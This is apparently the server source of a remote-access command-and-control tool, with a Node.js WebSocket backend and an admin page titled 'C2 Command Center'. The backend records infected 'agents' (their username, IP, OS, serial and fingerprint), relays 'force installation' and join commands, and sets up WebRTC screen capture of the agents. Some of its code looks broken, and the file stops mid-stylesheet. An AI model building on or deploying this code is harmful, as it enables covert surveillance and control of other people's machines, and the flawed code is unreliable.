const http = require('http');
const WebSocket = require('ws');
const { v4: uuidv4 } = require('uuid');
const { createClient } = require('@libsql/client');
const fs = require('fs');
const os = require('os');

// =====================================================

// =====================================================
// TURSO DATABASE SETUP - VERCEL OPTIMIZED
// PRODUCTION RESILIENT CONNECTION MANAGEMENT
// UPDATED SCHEMA WITH FINGERPRINT
// =====================================================

const RAW_URL = process.env.TURSO_DATABASE_URL || '';
const RAW_TOKEN = process.env.TURSO_AUTH_TOKEN || '';

const TURSO_DB_URL = RAW_URL.trim();

const TURSO_AUTH_TOKEN = RAW_TOKEN
 .replace(/^Bearer\s*/i, '')
 .trim();

let dbClient = null;
let dbReady = false;
let dbError = null;

// Prevent simultaneous initialization attempts
let dbInitPromise = null;

// Preserve existing in-memory variable
const memoryUsers = {};

// =====================================================
// CONNECTION INITIALIZATION RETRIES
// =====================================================

const DB_MAX_RETRIES = 7;

const DB_RETRY_DELAYS = [
 2000,
 4000,
 8000,
 15000,
 25000,
 40000
];

// Maximum random retry variation
const DB_RETRY_JITTER = 1500;

// =====================================================
// DATABASE ERROR LOGGING
// =====================================================

function logDBError(context, error) {
 console.error(`[DB] ${context}:`, {
 message: error?.message,
 name: error?.name,
 code: error?.code || error?.cause?.code,
 cause: error?.cause?.message || error?.cause,
 stack: error?.stack
 });
}

// =====================================================
// IDENTIFY CONNECTION ERRORS
// =====================================================

function isConnectionError(error) {
 const messages = [];

 let current = error;

 // Inspect nested error causes
 for (let i = 0; current && i < 5; i++) {
 messages.push(
 current.message,
 current.code,
 current.name
 );

 current = current.cause;
 }

 const message = messages
 .filter(Boolean)
 .join(' ')
 .toLowerCase();

 return [
 'fetch failed',
 'econnreset',
 'econnrefused',
 'econnaborted',
 'etimedout',
 'timeout',
 'timed out',
 'enotfound',
 'eai_again',
 'socket',
 'network',
 'connection reset',
 'connection refused',
 'und_err',
 'connection error',
 'connection closed',
 'socket hang up',
 'dns',
 'tls',
 'ssl',
 'temporary failure',
 'too many requests',
 'rate limit',
 'service unavailable',
 'bad gateway',
 'gateway timeout'
 ].some(term => message.includes(term));
}

// =====================================================
// INVALIDATE FAILED DATABASE CONNECTION
// =====================================================

function invalidateDB(error) {
 dbReady = false;
 dbClient = null;

 if (error) {
 dbError = error?.message || 'Database connection lost';
 }
}

// =====================================================
// DATABASE SCHEMA
// UPDATED: INCLUDES FINGERPRINT COLUMN
// =====================================================

async function ensureSchema(client) {
 if (!client) {
 throw new Error(
 'Cannot create schema: Turso client unavailable.'
 );
 }

 // USERS TABLE - EXISTING STRUCTURE PRESERVED

 await client.execute(`
 CREATE TABLE IF NOT EXISTS users (
 id TEXT PRIMARY KEY,
 fingerprint TEXT,
 os TEXT,
 arch TEXT,
 user TEXT,
 ip TEXT,
 last_seen INTEGER,
 status TEXT DEFAULT 'Offline',
 created_at INTEGER DEFAULT (strftime('%s', 'now')),
 serial_number TEXT
 );
 `);

 // Check existing columns before migration.
 // This avoids silently ignoring genuine migration errors.

 const columns = await client.execute(
 'PRAGMA table_info(users)'
 );

 const existingColumns = new Set(
 columns.rows.map(row => row.name)
 );

 // FINGERPRINT COLUMN

 if (!existingColumns.has('fingerprint')) {
 await client.execute(`
 ALTER TABLE users ADD COLUMN fingerprint TEXT;
 `);

 console.log('[DB] Added fingerprint column.');
 }

 // SERIAL NUMBER COLUMN

 if (!existingColumns.has('serial_number')) {
 await client.execute(`
 ALTER TABLE users ADD COLUMN serial_number TEXT;
 `);

 console.log('[DB] Added serial_number column.');
 }

 // LOGS TABLE - EXISTING STRUCTURE PRESERVED

 await client.execute(`
 CREATE TABLE IF NOT EXISTS logs (
 id INTEGER PRIMARY KEY AUTOINCREMENT,
 message TEXT,
 timestamp INTEGER DEFAULT (strftime('%s', 'now'))
 );
 `);

 // USER LOGS TABLE - EXISTING STRUCTURE PRESERVED

 await client.execute(`
 CREATE TABLE IF NOT EXISTS user_logs (
 id INTEGER PRIMARY KEY AUTOINCREMENT,
 user_id TEXT,
 event_type TEXT,
 details TEXT,
 timestamp INTEGER DEFAULT (strftime('%s', 'now'))
 );
 `);

 // VERIFY DATABASE RESPONDS

 await client.execute('SELECT 1 AS schema_check');

 console.log(
 '[DB] Existing database schema verified with fingerprint/serial columns.'
 );

 return true;
}

// =====================================================
// CREATE AND TEST TURSO CONNECTION
// =====================================================

async function connectTurso() {
 if (!TURSO_DB_URL || !TURSO_AUTH_TOKEN) {
 throw new Error(
 'Missing TURSO_DATABASE_URL or TURSO_AUTH_TOKEN.'
 );
 }

 console.log('[DB] Creating Turso client...');

 const client = createClient({
 url: TURSO_DB_URL,
 authToken: TURSO_AUTH_TOKEN
 });

 // Test actual connection

 await client.execute('SELECT 1 AS health');

 console.log(
 '[DB] Turso connection test successful.'
 );

 // Verify existing schema

 await ensureSchema(client);

 // Only mark client ready after all checks succeed

 dbClient = client;
 dbReady = true;
 dbError = null;

 console.log('[DB] Database connection ready.');

 return client;
}

// =====================================================
// INITIALIZE DATABASE
// LAZY INITIALIZATION FOR VERCEL
// =====================================================

async function initDB() {

 // Reuse an already initialized client

 if (dbReady && dbClient) {
 return dbClient;
 }

 // Reuse initialization already in progress

 if (dbInitPromise) {
 return dbInitPromise;
 }

 dbInitPromise = (async () => {

 console.log('[DB] Starting database initialization...');

 console.log(
 '[DB] Database URL configured:',
 Boolean(TURSO_DB_URL)
 );

 console.log(
 '[DB] Authentication token loaded:',
 Boolean(TURSO_AUTH_TOKEN)
 );

 for (
 let attempt = 1;
 attempt <= DB_MAX_RETRIES;
 attempt++
 ) {

 try {

 console.log(
 `[DB] Connection attempt ${attempt}/${DB_MAX_RETRIES}`
 );

 const client = await connectTurso();

 console.log(
 '[DB] Database initialization successful.'
 );

 return client;

 } catch (error) {

 invalidateDB(error);

 logDBError(
 `Connection attempt ${attempt} failed`,
 error
 );

 if (attempt < DB_MAX_RETRIES) {

 const baseDelay =
 DB_RETRY_DELAYS[attempt - 1] || 60000;

 const jitter = Math.floor(
 Math.random() * DB_RETRY_JITTER
 );

 const delay = baseDelay + jitter;

 console.warn(
 `[DB] Retrying in ${(delay / 1000).toFixed(1)} seconds...`
 );

 await new Promise(resolve => {
 setTimeout(resolve, delay);
 });

 } else {

 console.error(
 '[DB] All connection attempts exhausted.'
 );

 }
 }
 }

 return null;

 })();

 try {

 return await dbInitPromise;

 } finally {

 // Always release initialization lock.
 // A future request can attempt recovery.

 dbInitPromise = null;

 }
}

// =====================================================
// GET DATABASE CLIENT
// ALL DATABASE ACCESS SHOULD USE THIS FUNCTION
// =====================================================

async function getDB() {

 if (dbReady && dbClient) {
 return dbClient;
 }

 const client = await initDB();

 if (!client || !dbReady) {
 throw new Error(
 `Turso unavailable: ${dbError || 'Connection failed'}`
 );
 }

 return client;
}

// =====================================================
// EXECUTE DATABASE QUERY
// =====================================================

async function executeDB(sql, params = []) {

 const client = await getDB();

 try {

 const result = await client.execute({
 sql,
 args: params
 });

 return result;

 } catch (error) {

 logDBError(
 'Database query failed',
 error
 );

 // Invalidate broken connections.
 // The next database request will reconnect.

 if (isConnectionError(error)) {

 invalidateDB(error);

 console.warn(
 '[DB] Connection lost. A fresh connection will be initialized on the next database request.'
 );

 }

 // Never automatically repeat writes.
 // A query may have completed before its response was lost.

 throw error;

 }
}

// =====================================================
// DATABASE QUERY HELPERS
// EXISTING FUNCTION NAMES PRESERVED
// =====================================================

// GENERAL QUERY

async function query(sql, params = []) {
 return executeDB(sql, params);
}

// RETURN ONE ROW

async function queryOne(sql, params = []) {
 const result = await executeDB(sql, params);

 return result.rows[0] ?? null;
}

// RETURN MULTIPLE ROWS

async function queryRows(sql, params = []) {
 const result = await executeDB(sql, params);

 return result.rows;
}

// =====================================================
// DATABASE STATUS
// =====================================================

function getDBStatus() {
 return {
 ready: dbReady,
 connected: Boolean(dbClient && dbReady),
 error: dbError
 };
}

// =====================================================
// DATABASE LOGGING
// =====================================================

function logDB(msg) {

 const timestamp = Date.now();

 console.log(
 `[${new Date(timestamp).toISOString()}] ${msg}`
 );

 // Keep application logging non-blocking

 if (dbReady && dbClient) {

 executeDB(
 'INSERT INTO logs (message, timestamp) VALUES (?, ?)',
 [
 String(msg),
 Math.floor(timestamp / 1000)
 ]
 ).catch(error => {

 console.error(
 '[DB LOG ERROR]',
 error.message
 );

 });
 }
}

// =====================================================
// USER EVENT LOGGING
// =====================================================

async function logUserEvent(
 userId,
 eventType,
 details = ''
) {

 if (!dbReady || !dbClient) {

 console.warn(
 '[DB] Skipping user event log: database unavailable.'
 );

 return;
 }

 try {

 await executeDB(
 `INSERT INTO user_logs
 (user_id, event_type, details, timestamp)
 VALUES (?, ?, ?, ?)`,
 [
 userId,
 eventType,
 details,
 Math.floor(Date.now() / 1000)
 ]
 );

 } catch (error) {

 console.error(
 '[DB USER LOG ERROR]',
 error.message
 );

 }
}

// =====================================================
// INITIALIZATION MESSAGE
// =====================================================

console.log(
 '[DB] Database module loaded. Connection will initialize on first query.'
);

// =====================================================
// WEBSOCKET SERVER
// =====================================================

const wss = new WebSocket.Server({ noServer: true });

// =====================================================
// WEBSOCKET HELPERS
// =====================================================

function sendMessage(ws, data) {
 if (ws && ws.readyState === WebSocket.OPEN) {
 ws.send(JSON.stringify(data));
 return true;
 }
 return false;
}

function notifyAdmin(adminId, message) {
 for (const client of wss.clients) {
 if (client.isAdmin && client.adminId === adminId && client.readyState === WebSocket.OPEN) {
 sendMessage(client, { type: 'notification', message });
 }
 }
}

function broadcastToAdmins(sender, msg) {
 for (const client of wss.clients) {
 if (client.isAdmin && client.readyState === WebSocket.OPEN) {
 sendMessage(client, msg);
 }
 }
}

function findAgentByUniqueID(uniqueId) {
 for (const client of wss.clients) {
 if (!client.isAdmin && client.uniqueId === uniqueId && client.readyState === WebSocket.OPEN) {
 return client;
 }
 }
 return null;
}

function isAgentConnected(uniqueId, excludedClient = null) {
 for (const client of wss.clients) {
 if (client !== excludedClient && !client.isAdmin && client.uniqueId === uniqueId && client.readyState === WebSocket.OPEN) {
 return true;
 }
 }
 return false;
}

// =====================================================
// WEBSOCKET CONNECTION HANDLING
// =====================================================
wss.on('headers', (headers, req) => {
    headers.push('Access-Control-Allow-Origin: *');
    headers.push('Access-Control-Allow-Methods: GET, POST');
    headers.push('Access-Control-Allow-Headers: Content-Type, Authorization');
});
wss.on('connection', (ws, req) => {
 const clientId = uuidv4().substring(0, 8);
 ws.id = clientId;
 ws.isAdmin = false;
 ws.adminId = null;
 ws.uniqueId = null;
 ws.isAlive = true;
 const remoteAddress = req.socket.remoteAddress || 'Unknown';

 logDB(`[+] WebSocket Connected: ${clientId}`);

ws.on('message', async (msgRaw) => {
 try {
 const data = JSON.parse(msgRaw.toString());
 if (!data || typeof data !== 'object') return;

 // ADMIN REGISTRATION
 if (data.type === 'register_admin') {
 ws.isAdmin = true;
 ws.adminId = clientId;
 logDB(`[ADMIN] 🛡️ Connected via port ${req.socket.remotePort}`);
 notifyAdmin(clientId, '🛡️ Admin Session Started');
 
 // CRITICAL: Fetch ALL users from DB immediately
 let allUsers = await queryRows('SELECT * FROM users ORDER BY last_seen DESC');
 
 // If DB is down, use memory fallback
 if (!dbReady || allUsers.length === 0) {
 // Convert memory users to DB format
 allUsers = Object.values(memoryUsers).map(u => ({
 id: u.id,
 os: u.os,
 arch: u.arch,
 user: u.user,
 ip: u.ip,
 last_seen: u.last_seen,
 status: u.status,
 serial_number: u.serial_number,
 fingerprint: u.fingerprint
 }));
 }

 const usersList = allUsers.map(u => ({
 id: u.id,
 os: u.os,
 arch: u.arch,
 user: u.user,
 ip: u.ip,
 last_seen: u.last_seen,
 status: u.status,
 serial_number: u.serial_number,
 fingerprint: u.fingerprint
 }));
 
 // Send the full list to the admin
 sendMessage(ws, { type: 'init_users', users: usersList });
 return;
 }

 // AGENT INFO — THE CRITICAL FIX
 if (data.type === 'info') {
 if (ws.isAdmin) return;

 const uniqueId = String(data.uniqueId || data.id || '').trim();
 if (!uniqueId || uniqueId.length > 255) {
 logDB('[WARN] Invalid agent unique ID');
 return;
 }

 ws.uniqueId = uniqueId;
 const now = Date.now();

 // Update memory fallback immediately
 memoryUsers[uniqueId] = {
 id: uniqueId,
 os: data.os || null,
 arch: data.arch || null,
 user: data.user || null,
 ip: data.ip || remoteAddress,
 last_seen: now,
 status: 'Online',
 serial_number: data.serialNumber || uniqueId,
 fingerprint: data.fingerprint || uniqueId
 };

 if (dbClient && dbReady) {
 const existingUser = await queryOne('SELECT * FROM users WHERE id = ?', [uniqueId]);

 const client = await getDB();

 if (!existingUser) {
 await client.execute({
 sql: `
 INSERT INTO users (
 id, fingerprint, os, arch, user, ip, last_seen, status, serial_number
 )
 VALUES (?, ?, ?, ?, ?, ?, ?, 'Online', ?)
 `,
 args: [
 uniqueId,
 data.fingerprint || uniqueId,
 data.os || null,
 data.arch || null,
 data.user || null,
 data.ip || remoteAddress,
 now,
 data.serialNumber || uniqueId
 ]
 });

 logDB(`[AGENT] 🆕 NEW: ${uniqueId} (${data.os || 'unknown'})`);

 await logUserEvent(
 uniqueId,
 'INIT',
 `New connection from ${data.ip || remoteAddress}`
 );
 } else {
 await client.execute({
 sql: `
 UPDATE users SET
 last_seen = ?,
 status = 'Online',
 os = COALESCE(?, os),
 arch = COALESCE(?, arch),
 user = COALESCE(?, user),
 ip = COALESCE(?, ip),
 serial_number = COALESCE(?, serial_number),
 fingerprint = COALESCE(?, fingerprint)
 WHERE id = ?
 `,
 args: [
 now,
 data.os || null,
 data.arch || null,
 data.user || null,
 data.ip || remoteAddress,
 data.serialNumber || uniqueId,
 data.fingerprint || uniqueId,
 uniqueId
 ]
 });

 logDB(`[AGENT] 🔄 REJOIN: ${uniqueId} (${data.os || 'unknown'})`);

 await logUserEvent(
 uniqueId,
 'REJOIN',
 `Reconnected from ${data.ip || remoteAddress}`
 );
 }
 // Notify all admins about this user update
 for (const client of wss.clients) {
 if (client.readyState === WebSocket.OPEN && client.isAdmin) {
 sendMessage(client, {
 type: 'user_update',
 id: uniqueId,
 info: data,
 lastSeen: now,
 });
 }
 }
 }
 return;
 }

 // HEARTBEAT
 if (data.type === 'heartbeat') {
 if (!ws.isAdmin && ws.uniqueId) {
 const now = Date.now();

 // Update memory fallback
 if (memoryUsers[ws.uniqueId]) {
 memoryUsers[ws.uniqueId].last_seen = now;
 memoryUsers[ws.uniqueId].status = 'Online';
 }

 // Update Turso database
 try {
 const client = await getDB();

 await client.execute({
 sql: `
 UPDATE users
 SET last_seen = ?
 WHERE id = ?
 `,
 args: [now, ws.uniqueId]
 });

 await logUserEvent(
 ws.uniqueId,
 'HEARTBEAT',
 `Last seen: ${new Date(now).toISOString()}`
 );

 } catch (error) {
 console.error(
 `[HEARTBEAT] Database update failed for ${ws.uniqueId}:`,
 error.message
 );
 }

 // Notify admins of heartbeat to keep UI fresh without full refresh
 for (const client of wss.clients) {
 if (client.readyState === WebSocket.OPEN && client.isAdmin) {
 sendMessage(client, {
 type: 'heartbeat',
 id: ws.uniqueId,
 lastSeen: now
 });
 }
 }
 }
 return;
 }

// REPLACE THIS SECTION IN server.txt

 // WEBRTC SIGNALING - CORRECTED FLOW WITH DETAILED LOGGING
// ---------------------------------------------------------
// Flow:
// 1. Agent sends Offer -> Server creates Answer -> Server sends Answer to Agent
// 2. Admin joins -> Server relays Agent's Offer to Admin
// 3. Admin sends Answer -> Server relays Answer to Agent
// 4. ICE Candidates flow both ways via the single PeerConnection
// ---------------------------------------------------------

if (['offer', 'answer', 'candidate'].includes(data.type)) {
 
 // Case 1: Agent -> Server (Offer or ICE Candidate)
 if (!ws.isAdmin && data.targetId === 'admin' && ws.uniqueId) {
  
  if (data.type === 'offer') {
   logDB(`[WEBRTC] 📤 AGENT OFFER | From: ${ws.uniqueId}`);
   
   try {
    // 1. Check if we already have a peer connection for this agent
    let peer = ws.peerConnection;
    
    // If not, create one
    if (!peer) {
     peer = new RTCPeerConnection({
      iceServers: [{ urls: 'stun:stun.l.google.com:19302' }]
     });
     ws.peerConnection = peer;
     
     // Listen for ICE candidates from the server-side peer and send them to the Agent
     peer.onicecandidate = (event) => {
      if (event.candidate) {
       sendMessage(ws, {
        type: 'candidate',
        candidate: event.candidate,
        targetId: ws.uniqueId
       });
      }
     };
    }

    // 2. Set the remote description (the Offer from the agent)
    await peer.setRemoteDescription(new RTCSessionDescription(data.sdp));
    
    // 3. Create an Answer
    const answer = await peer.createAnswer();
    
    // 4. Set the local description (the Answer)
    await peer.setLocalDescription(answer);
    
    // 5. Send the Answer back to the Agent
    sendMessage(ws, {
     type: 'answer',
     sdp: answer.sdp,
     targetId: ws.uniqueId
    });
    
    logDB(`[WEBRTC] 📥 ADMIN ANSWER | Sent to: ${ws.uniqueId}`);
    
    // Store the peer connection for later use (ICE candidates, etc.)
    // Note: ws.peerConnection is already set above if it was null
    
   } catch (err) {
    logDB(`[WEBRTC ERROR] Failed to process offer from ${ws.uniqueId}: ${err.message}`);
   }
   
  } else if (data.type === 'candidate') {
   logDB(`[WEBRTC] 📤 AGENT CANDIDATE | From: ${ws.uniqueId}`);
   
   // Add the candidate to the existing peer connection
   if (ws.peerConnection) {
    try {
     await ws.peerConnection.addIceCandidate(new RTCIceCandidate(data.candidate));
    } catch (e) {
     logDB(`[WEBRTC WARN] Failed to add ICE candidate: ${e.message}`);
    }
   }
  }
  
  return;
 }

 // Case 2: Admin -> Server (Answer or ICE Candidate)
 if (ws.isAdmin && data.targetId) {
  const targetWs = findAgentByUniqueID(String(data.targetId));

  if (targetWs && targetWs.readyState === WebSocket.OPEN) {
   
   if (data.type === 'answer') {
    logDB(`[WEBRTC] 📥 ADMIN ANSWER | To: ${data.targetId}`);
    
    // If the Admin is sending an answer (e.g., if Admin initiated), 
    // we might need to set it on the server's peer connection if it exists.
    // However, in our flow, the Server generates the Answer.
    // This block handles if the Admin sends an answer manually or if we switch to Admin-initiated.
    if (ws.peerConnection) {
     try {
      await ws.peerConnection.setRemoteDescription(new RTCSessionDescription(data.sdp));
     } catch (e) {
      logDB(`[WEBRTC WARN] Failed to set admin answer: ${e.message}`);
     }
    }
    
    // Also forward the answer to the Agent if it hasn't received it yet
    // (In our current flow, the server sends the answer directly to the agent above, 
    // so this might be redundant unless we change the flow to Admin-initiated)
    sendMessage(targetWs, data);
    
   } else if (data.type === 'candidate') {
    logDB(`[WEBRTC] 📥 ADMIN CANDIDATE | To: ${data.targetId}`);
    
    // Add the candidate to the existing peer connection
    if (ws.peerConnection) {
     try {
      await ws.peerConnection.addIceCandidate(new RTCIceCandidate(data.candidate));
     } catch (e) {
      logDB(`[WEBRTC WARN] Failed to add admin ICE candidate: ${e.message}`);
     }
    }
    
    // Forward the candidate to the Agent
    sendMessage(targetWs, data);
   }
   
  } else {
   logDB(`[WARN] ⚠️ WebRTC target not connected: ${data.targetId}`);
  }
  
  return;
 }
}

// ADMIN JOIN -> SELECTED AGENT
if (data.type === 'join') {
 if (!ws.isAdmin || !data.targetId) {
  return;
 }

 const targetId = String(data.targetId);
 const targetWs = findAgentByUniqueID(targetId);

 if (targetWs && targetWs.readyState === WebSocket.OPEN) {
  // Relay the join request to the agent
  sendMessage(targetWs, {
   type: 'join',
   targetId: targetId
  });

  logDB(`[JOIN] 🔗 Join request forwarded to agent: ${targetId}`);
  
  // Optional: If you want the agent to start capturing immediately upon join,
  // you can trigger START_CAPTURE here or wait for the agent to send its own offer.
  // In your current flow, the agent sends the offer after receiving the join ack.
 } else {
  logDB(`[JOIN ERROR] ❌ Agent not connected: ${targetId}`);
 }

 return;
}


 // FORCE INSTALLATION / JOIN REQUEST
 if (data.type === 'request_join') {
 if (ws.isAdmin) {
 const targetWs = findAgentByUniqueID(String(data.targetId));

 if (targetWs && targetWs.readyState === WebSocket.OPEN) {
 sendMessage(targetWs, {
 type: 'request_join',
 targetId: data.targetId,
 from: 'admin'
 });

 logDB(`[ADMIN] 🚀 Requested join to ${data.targetId}`);

 await logUserEvent(
 data.targetId,
 'ADMIN_JOIN',
 `Admin ${ws.id} requested join`
 );

 } else {
 logDB(`[WARN] ⚠️ Agent ${data.targetId} not connected for join`);
 }
 }
 return;
 }

 } catch (error) {
 logDB(`[ERR] ❌ Message processing error: ${error.message}`);
 }
 });

 ws.on('pong', () => {
 ws.isAlive = true;
 });

 ws.on('close', async () => {
 logDB(`[-] Client Disconnected: ${ws.id}`);

 if (!ws.isAdmin && ws.uniqueId) {
 const uniqueId = ws.uniqueId;

 if (!isAgentConnected(uniqueId, ws)) {

 // Update memory fallback
 if (memoryUsers[uniqueId]) {
 memoryUsers[uniqueId].status = 'Offline';
 memoryUsers[uniqueId].last_seen = Date.now();
 }

 // Update Turso database
 try {
 const client = await getDB();

 await client.execute({
 sql: `
 UPDATE users
 SET status = 'Offline', last_seen = ?
 WHERE id = ?
 `,
 args: [Date.now(), uniqueId]
 });

 logDB(`[AGENT] 🔴 Offline: ${uniqueId}`);

 await logUserEvent(
 uniqueId,
 'OFFLINE',
 `Disconnected at ${new Date().toISOString()}`
 );

 } catch (error) {
 logDB(`[DB ERR] Disconnect update: ${error.message}`);
 }
 }
 }

 broadcastToAdmins(ws, { type: 'refresh_users' });
 });

 ws.on('error', (error) => {
 logDB(`[WS ERR] ${ws.id}: ${error.message}`);
 });
});

// =====================================================
// WEBSOCKET HEARTBEAT
// =====================================================

const heartbeat = setInterval(() => {
 for (const ws of wss.clients) {
 if (ws.isAlive === false) { ws.terminate(); continue; }
 ws.isAlive = false;
 if (ws.readyState === WebSocket.OPEN) { ws.ping(); }
 }
}, 30000);

wss.on('close', () => { clearInterval(heartbeat); });


// =====================================================
// SERVER STARTUP — VERCEL SERVERLESS FUNCTION
// =====================================================

module.exports = async (req, res) => {
 // Handle WebSocket Upgrade
 const upgradeHeader = req.headers['upgrade'] || '';
 if (upgradeHeader.toLowerCase() === 'websocket') {
 const url = new URL(req.url, `http://${req.headers.host}`);
 
 const dummyRes = {
 writeHead: (status, headers) => {
 res.writeHead(status, headers);
 },
 end: () => {
 // Do nothing, the WebSocket server will handle the rest
 }
 };

 wss.handleUpgrade(req, req.socket, Buffer.from(''), (socket) => {
 wss.emit('connection', socket, req);
 });

 return;
 }


 // Handle HTTP Requests (Health Check, Admin Panel)
 if (req.method === 'GET' && req.url === '/health') {
 try {
 // Initialize or retrieve the database client
 const client = await getDB();

 // Verify actual database connectivity
 await client.execute('SELECT 1 AS health_check');

 res.json({
 status: 'ok',
 service: 'screen-connect',
 database: 'connected',
 uptime: process.uptime(),
 db_type: 'turso/libsql',
 db_ready: true,
 error: null,
 });

 } catch (error) {

 console.error('[HEALTH] Database check failed:', error);

 res.status(503).json({
 status: 'degraded',
 service: 'screen-connect',
 database: 'disconnected',
 uptime: process.uptime(),
 db_type: 'libsql',
 error: error.message,
 db_ready: false,
 });
 }

 return;
 }


 if (req.method === 'GET' && req.url === '/') {
 res.send(adminHTML);
 return;
 }

 if (req.method === 'GET' && req.url === '/admin.html') {
 res.setHeader('Content-Type', 'text/html');
 res.send(adminHTML);
 return;
 }

 // Default response
 res.statusCode = 404;
 res.end('Not Found');
};

// =====================================================
// ADMIN PANEL HTML
// UPDATED: ADDED FINGERPRINT COLUMN TO TABLE
// UPDATED: ADDED WEBRTC SIGNALLING LOGIC
// =====================================================

const adminHTML = `
<!DOCTYPE html>
<html lang="en">
<head>
 <meta charset="UTF-8">
 <meta name="viewport" content="width=device-width, initial-scale=1.0">
 <title>C2 Command Center</title>
 <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet">
 <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
 <style>
 :root {
 --bg-base: #080b12;
 --bg-surface: #0f1523;
 --bg-surface-hover: #182033;
 --bg-glass: rgba(15, 21, 35, 0.7);
 --text-main: #e2e8f0;
 --text-muted: #64748b;
 --accent: #0ea5e9;
 --accent-glow: rgba(14, 165, 233, 0.4);
 --success: #10b981;
 --success-glow: rgba(16, 185, 129, 0.3);
 --border: #1e293b;
 --border-light: rgba(255, 255, 255, 0.05);
 }

 * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Inter', sans-serif; }

 body {
 background-color: var(--bg-base);
 color: var(--text-main);
 display: flex;
 height: 100vh;
 overflow: hidden;
 background-image:
 radial-gradient(circle at 15% 50%, rgba(14, 165, 233, 0.05), transparent 25%),
 radial-gradient(circle at 85% 30%, rgba(16, 185, 129, 0.03), transparent 25%);
 }

 .sidebar {
 width: 260px;
 background-color: var(--bg-glass);
 backdrop-filter: blur(12px);
 border-right: 1px solid var(--border-light);
 display: flex;
 flex-direction: column;
 padding: 24px 0;
 z-index: 10;
 }

 .logo-area {
 padding: 0 24px 32px 24px;
 font-size: 1.25rem;
 font-weight: 700;
 letter-spacing: -0.5px;
 display: flex;
 align-items: center;
 gap: 12px;
 color: #fff;
 }

 .logo-area i {
 color: var(--accent);
 font-size: 1.4rem;
 filter: drop-shadow(0 0 8px var(--accent-glow));
 }

 .nav-menu {
 flex: 1;
 overflow-y: auto;
 display: flex;
 flex-direction: column;
 gap: 4px;
 padding: 0 12px;
 }

 .nav-item {
 padding: 12px 16px;
 display: flex;
 align-items: center;
 gap: 14px;
 color: var(--text-muted);
 cursor: pointer;
 transition: all 0.2s ease;
 text-decoration: none;
 font-size: 0.9rem;
 font-weight: 500;
 border-radius: 8px;
 position: relative;
 }

 .nav-item:hover {
 background-color: var(--bg-surface-hover);
 color: var(--text-main);
 }

 .nav-item.active {
 background: linear-gradient(90deg, rgba(14, 165, 233, 0.15) 0%, transparent 100%);
 color: var(--accent);
 border-left: 3px solid var(--accent);
 border-radius: 4px 8px 8px 4px;
 }

 .nav-item i {
 width: 20px;
 text-align: center;
 font-size: 1.1rem;
 }

 .build-btn-container {
 padding: 24px;
 border-top: 1px solid var(--border-light);
 }

 .build-btn {
 width: 100%;
 padding: 12px;
 background: linear-gradient(135deg, var(--accent), #0284c7);
 color: #fff;
 border: none;
 border-radius: 8px;
 font-weight: 600;
 font-size: 0.9rem;
 cursor: pointer;
 transition: all 0.3s ease;
 display: flex;
 justify-content: center;
 align-items: center;
 gap: 8px;
 box-shadow: 0 4px 12px var(--accent-glow);
 }

 .build-btn:hover {
 transform: translateY(-1px);
 box-shadow: 0 6px 16px var(--accent-glow);
 }

 .main-content {
 flex: 1;
 display: flex;
 flex-direction: column;
 overflow: hidden;
 position: relative;
 }

 .top-header {
 height: 72px;
 display: flex;
 align-items: center;
 justify-content: space-between;
 padding: 0 32px;
 border-bottom: 1px solid var(--border-light);
 background-color: var(--bg-glass);
 backdrop-filter: blur(12px);
 z-index: 5;
 }

 .search-bar {
 display: flex;
 align-items: center;
 background-color: var(--bg-surface);
 border: 1px solid var(--border-light);
 border-radius: 8px;
 padding: 10px 16px;
 width: 380px;
 transition: all 0.3s ease;
 }

 .search-bar:focus-within {
 border-color: var(--accent);
 box-shadow: 0 0 0 3px var(--accent-glow);
 }

 .search-bar i {
 color: var(--text-muted);
 margin-right: 12px;
 }

 .search-bar input {
 background: transparent;
 border: none;
 color: var(--text-main);
 width: 100%;
 outline: none;
 font-size: 0.9rem;
 }

 .header-actions {
 display: flex;
 gap: 24px;
 color: var(--text-muted);
 font-size: 1.1rem;
 }

 .header-actions i {
 cursor: pointer;
 transition: color 0.2s;
 }

 .header-actions i:hover {
 color: var(--text-main);
 }

 .content-body {
 padding: 32px;
 overflow-y: auto;
 flex: 1;
 }

 .page-title {
 font-size: 1.6rem;
 font-weight: 600;
 margin-bottom: 24px;
 letter-spacing: -0.5px;
 }

 .stats-grid {
 display: grid;
 grid-template-columns: repeat(auto-fit, minmax(220px, 1fr));
 gap: 20px;
 margin-bottom: 32px;
 }

 .stat-card {
 background-color: var(--bg-surface);
 border: 1px solid var(--border-light);
 border-radius: 12px;
 padding: 24px;
 display: flex;
 flex-direction: column;
 gap: 12px;
 position: relative;
 overflow: hidden;
 transition: transform 0.2s;
 }

 .stat-card:hover {
 transform: translateY(-2px);
 border-color: rgba(255,255,255,0.1);
 }

 .stat-card::before {
 content: '';
 position: absolute;
 top: 0; left: 0; width: 100%; height: 2px;
 background: linear-gradient(90deg, transparent, var(--border-light), transparent);
 }

 .stat-card .title {
 color: var(--text-muted);
 font-size: 0.8rem;
 text-transform: uppercase;
 letter-spacing: 1px;
 font-weight: 600;
 }

 .stat-card .value {
 font-size: 2.2rem;
 font-weight: 700;
 }

 .stat-card .value.online { color: var(--success); text-shadow: 0 0 12px var(--success-glow); }
 .stat-card .value.accent { color: var(--accent); text-shadow: 0 0 12px var(--accent-glow); }

 .data-panel {
 background-color: var(--bg-surface);
 border: 1px solid var(--border-light);
 border-radius: 12px;
 overflow: hidden;
 }

 .panel-header {
 padding: 20px 24px;
 border-bottom: 1px solid var(--border-light);
 font-weight: 600;
 display: flex;
 justify-content: space-between;
 align-items: center;
 background: rgba(255,255,255,0.01);
 }

 .table-header {
 display: grid;
 grid-template-columns: 60px 2fr 1.5fr 1fr 1fr 1fr 1fr;
 padding: 16px 24px;
 background-color: rgba(0, 0, 0, 0.2);
 color: var(--text-muted);
 font-size: 0.75rem;
 text-transform: uppercase;
 letter-spacing: 1px;
 font-weight: 600;
 border-bottom: 1px solid var(--border-light);
 }

 .table-row {
 display: grid;
 grid-template-columns: 60px 2fr 1.5fr 1fr 1fr 1fr 1fr;
 padding: 18px 24px;
 border-bottom: 1px solid var(--border-light);
 align-items: center;
 transition: all 0.2s ease;
 cursor: pointer;
 }

 .table-row:hover {
 background-color: var(--bg-surface-hover);
 transform: scale(1.002);
 }

 .table-row:last-child {
 border-bottom: none;
 }

 .custom-checkbox {
 width: 20px;
 height: 20px;
 border: 2px solid var(--text-muted);
 border-radius: 6px;
 display: flex;
